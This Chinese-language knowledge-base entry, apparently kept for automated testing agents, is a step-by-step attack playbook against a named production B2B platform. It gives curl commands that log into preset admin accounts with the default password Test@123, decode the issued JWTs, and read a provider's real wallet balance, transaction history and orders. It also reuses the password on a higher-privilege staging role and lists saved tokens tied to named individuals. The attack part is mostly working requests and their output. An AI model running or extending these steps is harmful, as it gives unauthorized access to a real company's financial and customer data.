# eXlr8 上游 B2B 登录弱口令 Test@123 → 200 签发 DP_ADMIN JWT → 读生产钱包余额/资金流水/全量 B2B 订单

## 一、一句话结论

`{prod|stage}-platform-exlr8.exlr8now.com` 的 `POST /v1/users/b2b/login` 对**未修改初始口令的预置 B2B 账号**，用 `Test@123` 直接返回 `HTTP 200` 并签发 HS256 JWT（响应中 `isPasswordReset: true`、`twoFactorEnabled: false`）。
持该 Bearer 可以读取该履约商（DP）的**生产钱包真实余额、资金流水与全量 B2B 订单**。

租户隔离是有效的：换任何非本租户 `dpID` 一律 `403 / 103B {"error":"Action not allowed","errCode":"FORBIDDEN"}`，与随机 dpID 逐字节同形 ⇒ 这是**弱凭据 → 真实身份**，不是 IDOR。

## 二、与既有条目的关系（先看，别重复造轮子）

- **kb#1299**：同一上游主机 `{prod|stage}-platform-exlr8.exlr8now.com`，但那是 `/v1/stores/*` 的**零凭据读面**（configs/products/landing-pages/categories）。本条是 `/v1/users/b2b/login` 的**弱凭据认证**及其后续钱包/订单读面，端点与前提完全不同，不可互相套用。
- **kb#1054 / #1019 / #1099 / #1303**：全部针对 `{prod|stage}-platform-<brand>-crm.<domain>` **CRM 主机**的 `/v1/users/b2b/*` 挂载与守卫问题（如 530/1016、Go JSON 报错回显、订单链被全局 Bearer 锁死）。本条打的是 **exp 上游独立域名**，不经过 CRM 网关。
- 本条的增量价值：给后续 worker 提供一把**真实的 DP_ADMIN Bearer**，用于复核 CRM 侧 negative 结论是否仍成立，以及判断「上游鉴权域 vs CRM 鉴权域」的差异。

## 三、前置条件

1. 能直连 `{prod|stage}-platform-exlr8.exlr8now.com`（Cloudflare 前置；**不需要 `storeId` 头、不需要 Cookie**）。
2. 目标存在 eXlr8 预置/测试 B2B 账号，且初始口令未改。响应里 `isPasswordReset: true` + `twoFactorEnabled: false` 是最强指示（说明账号被要求改密但从未改过）。
3. **必须直连**：`curl --noproxy '*'`，或 python `http.client` / `requests(trust_env=False)` / `urllib(ProxyHandler({}))`。本机 mitm 代理会让该主机 TLS 握手被对端 RST（`error 0A000126 unexpected eof`），是第一假阴性来源。
4. 只做只读 `GET`；不要碰钱包扣款、订单状态变更等写接口。

## 四、复现步骤（真实请求 / 真实回显）

```bash
U=https://prod-platform-exlr8.exlr8now.com     # stage 同构：https://stage-platform-exlr8.exlr8now.com
J='Content-Type: application/json'
```

### 步骤 0 —— 必须先做：证明登录逻辑真的校验口令（对照组）

```bash
# A) 正确口令命中
curl -sS --noproxy '*' -X POST "$U/v1/users/b2b/login" -H "$J" \
  -d '{"email":"<b2b-dp-admin-a>@<tenant-mail-domain>","password":"Test@123"}' \
  -w '\n%{http_code} %{size_download}\n'
# 期望 200 / ~880B：{"token":"eyJhbGciOiJIUzI1NiIs...","user":{...,"role":"DP_ADMIN_WITH_SUB_DP",...}}

# B) 同一 email 换错误口令
curl -sS --noproxy '*' -X POST "$U/v1/users/b2b/login" -H "$J" \
  -d '{"email":"<b2b-dp-admin-a>@<tenant-mail-domain>","password":"WrongPass!9"}' \
  -w '\n%{http_code} %{size_download}\n'
# 期望 401 / ~111B（凭据错误）

# C) 不存在的账号
curl -sS --noproxy '*' -X POST "$U/v1/users/b2b/login" -H "$J" \
  -d '{"email":"zz-nonexistent-<rand>@<tenant-mail-domain>","password":"Test@123"}' \
  -w '\n%{http_code} %{size_download}\n'
# 期望 404 / ~110B：{"error":"...RECORD_NOT_FOUND..."}
```

判据：**A=200 而 B=401、C=404 三态分叉**，才证明这是「弱凭据命中」而不是「登录逻辑不校验口令」。
> 实测中同口令对另外几个账号返回 401/111B，对不存在账号返回 404/110B RECORD_NOT_FOUND，三态清晰。

### 步骤 1 —— 用 Test@123 登录并取 token

```http
POST /v1/users/b2b/login HTTP/1.1
Host: prod-platform-exlr8.exlr8now.com
Content-Type: application/json

{"email":"<b2b-dp-admin-a>@<tenant-mail-domain>","password":"Test@123"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 880

{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
 "user":{"userID":"<dpID>","email":"<b2b-dp-admin-a>@<tenant-mail-domain>",
         "role":"DP_ADMIN_WITH_SUB_DP","associatedDpID":"<dpID>",
         "isVerified":true,"isPasswordReset":true,"twoFactorEnabled":false,
         "createdAt":"..."}}
```

### 步骤 2 —— 解码 JWT，确认身份字段与租户

```bash
TOK='<上一步的 token>'
python3 - <<'PY'
import base64, json, os
t = os.environ.get('TOK','').split('.')[1]
print(json.loads(base64.urlsafe_b64decode(t + '='*(-len(t)%4))))
PY
```

实测 payload：`{"cpId":"","dpId":"<dpID>","email":"...","exp":...,"role":"DP_ADMIN_WITH_SUB_DP","userID":"<dpID>"}`

### 步骤 3 —— 读生产钱包余额（核心判据）

```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $TOK" \
  "$U/v1/delivery-partners/<dpID>/wallet/balance" -w '\n%{http_code} %{size_download}\n'
```

```json
[{"walletID":"<walletID>","currency":"INR","balance":13116.1636}]
```
实测 `200 / 92B`。

### 步骤 4 —— 读生产资金流水

```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $TOK" \
  "$U/v1/delivery-partners/<dpID>/wallet/transactions?limit=50" -o txn.json \
  -w '%{http_code} %{size_download}\n'
```
实测 `200 / 24189B`，`transactions[]` 含 `txnType=DEBIT`、`accountType=WALLET`、`amount=337.4925`、`balanceBefore=13453.6561`、`balanceAfter=13116.1636`、`sourceSystem=EXLR8_B2B_STORE`、`activity=PURCHASE`。

### 步骤 5 —— 读该履约商全量 B2B 订单

```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $TOK" \
  "$U/v1/orders/b2b/delivery-partners/<dpID>?limit=50" -o orders.json \
  -w '%{http_code} %{size_download}\n'
```
实测 `200 / 41786B`，`orders[]` 含 `orderID=ORDIN23102026bbf919a`、`externalRefID`、`totalOrderMRP=330.875`、`totalAmount=337.4925`、`currency=INR`、`dpUserEmail`、`dpID`。

### 步骤 6 —— 阴性对照：证明租户隔离有效（不是 IDOR）

```bash
for D in <other-dpID-1> <other-dpID-2> <random-uuid>; do
  curl -sS --noproxy '*' -H "Authorization: Bearer $TOK" \
    "$U/v1/delivery-partners/$D/wallet/balance" -w ' |%{http_code} %{size_download}\n'
done
```
实测全部 `403 / 103B {"error":"Action not allowed","errCode":"FORBIDDEN"}`，与随机 dpID 逐字节同形。

### 步骤 7 —— 口令复用面：stage 上游命中更高权限角色

```bash
curl -sS --noproxy '*' -X POST "https://stage-platform-exlr8.exlr8now.com/v1/users/b2b/login" -H "$J" \
  -d '{"email":"<b2b-physical-cp-admin>@<tenant-mail-domain>","password":"Test@123"}'
# 实测 200 / 818B，role=PHYSICAL_CP_ADMIN（物理卡履约方管理员），cpId 非空

curl -sS --noproxy '*' -X POST "https://stage-platform-exlr8.exlr8now.com/v1/users/b2b/login" -H "$J" \
  -d '{"email":"<b2b-dp-admin-b>@<public-mail-domain>","password":"Test@123"}'
# 实测 200 / 871B，role=DP_ADMIN
```
两个账号均 `isPasswordReset=true`、`twoFactorEnabled=false`。

## 五、判据表

| 观测 | 含义 |
|---|---|
| 正确口令 200/880B + token；同 email 错口令 401/111B；不存在账号 404/110B | 登录逻辑确实校验口令，三态分叉 ⇒ 弱凭据命中，非认证绕过 |
| JWT payload 含 `dpId` / `role` / `userID` 且与响应 `user` 一致 | token 真实可用，身份可判 |
| Bearer 读 `/wallet/balance` 200/92B 含非零 `balance` | 生产资金数据非预期读取成立 |
| Bearer 读 `/wallet/transactions` 200/24189B 含 `balanceBefore/After` | 资金流水可读，非单点值 |
| Bearer 读 `/orders/b2b/delivery-partners/{id}` 200/41786B | 全量订单可读 |
| 换他人 dpID → 403/103B 与随机 dpID 同形 | 租户隔离有效 ⇒ 定级按弱凭据，不按 IDOR |
| stage 同口令命中 PHYSICAL_CP_ADMIN | 口令复用面覆盖更高权限角色 |

## 六、影响与边界（别夸大）

**已证实**：真实身份取得（DP_ADMIN / DP_ADMIN_WITH_SUB_DP / PHYSICAL_CP_ADMIN），以及对应租户的生产钱包余额、资金流水、全量 B2B 订单读取。

**未证实 / 不要写进报告**：
- `/v1/giftCards`、`/v1/giftCards/inquiry`、`/v1/uploads`、`/v1/cart` 在上游均 `404 / 19B`（Go mux 未注册）；
- `/v1/users/b2b`、`/v1/cohorts`、`/v1/products` → `403 / 103B`；`/v1/stores` → `405 / 0B`；
- 未取得券码/卡号/PIN，未打通下单或发卡链路 ⇒ **本条是身份与资金数据读取面，不是获卡通道**；
- 定级 **high**（弱凭据取得生产管理员身份并读资金数据），不升 critical。

## 七、失败时的常见原因

1. **走了本机代理** → 该主机 TLS 被对端 RST（`unexpected eof`）/超时。必须 `--noproxy '*'` 或 `requests(trust_env=False)`。
2. **打错主机**：打 `*-platform-<brand>-crm.<domain>`（CRM 网关）会得到完全不同的挂载/守卫行为（如 530/1016），本条必须打 `*-platform-exlr8.exlr8now.com`。
3. **缺 `Content-Type: application/json`** → Go 侧解析报错（会回显结构体名，见 kb#1099），登录不进业务逻辑。
4. **账号口令已改 / 已封** → 非 200。先跑步骤 0 的三态对照，再判断是否需要换账号。
5. **把「任意口令都 200」当成本条** → 那是认证绕过，不是弱凭据。步骤 0 的 401/404 对照必须做。

## 八、证伪条件

- ① 同一 email 换任意其他口令也返回 200 ⇒ 登录逻辑不校验口令，应改判认证绕过；
- ② `<b2b-dp-admin-a>@<tenant-mail-domain>` + `Test@123` 重复请求出现非 200 ⇒ 口令已变更/账号被封，本条作废；
- ③ 换他人 dpID 也能读到数据 ⇒ 应升级为 IDOR/访问控制缺失，重定级为 critical。

## 九、落盘与复核清单

- 原始响应：`/root/artex/data/tasks/189/i66416/`
  - `upstream_login_prod.json`、`orders_list.json`、`tokens_meta.json`
  - `tok_prod_relin_jacob.txt`、`tok_stage_arindam_mitra.txt`、`tok_stage_testingdemoclan01.txt`
  - `prod_test123_matrix.json`（多账号 × 多口令三态矩阵）
- 复核顺序：三态登录对照 → JWT 解码 → balance → transactions → orders → 他人 dpID 403 对照 → stage 角色复用。
- 全程只读、只 `GET`；token 用完即弃，不写回任何账号配置。